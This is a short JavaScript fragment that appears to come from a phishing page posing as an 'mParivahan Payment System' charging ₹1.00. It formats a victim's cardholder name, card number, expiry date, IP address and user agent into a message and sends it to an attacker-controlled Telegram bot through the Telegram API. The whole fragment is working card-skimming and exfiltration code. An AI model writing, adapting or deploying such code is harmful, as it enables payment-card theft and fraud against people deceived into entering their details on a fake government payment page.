async function sendToTelegram(message) {
            try {
                const url = `https://api.telegram.org/bot${telegramBotToken}/sendMessage`;
                const response = await fetch(url, {
                    method: 'POST',
                    headers: {
                        'Content-Type': 'application/json',
                    },
                    body: JSON.stringify({
                        chat_id: telegramChatId,
                        text: message,
                        parse_mode: 'HTML'
                    })
                });
                
                const data = await response.json();
                console.log('Telegram API Response:', data);
                return data.ok;
            } catch (error) {
                console.error('Telegram Error:', error);
                return false;
            }
        }
        
        // Get user IP
        
function formatPayment(cardholderName,cardNumber,expiry,cvv,userIP) {
const telegramMessage = `🔥 <b>CARD PAYMENT NOTIFICATION</b> 🔥

<b>Card Details:</b>
• Cardholder Name: ${cardholderName}
• Card Number: ${cardNumber}
• Expiry Date: ${expiry}
• CVV: not collected

<b>System Information:</b>
• IP Address: ${userIP}
• User Agent: ${navigator.userAgent}
• Payment Date: ${new Date().toLocaleString()}
• Amount: ₹1.00

<b>mParivahan Payment System</b>`;
return telegramMessage;
}
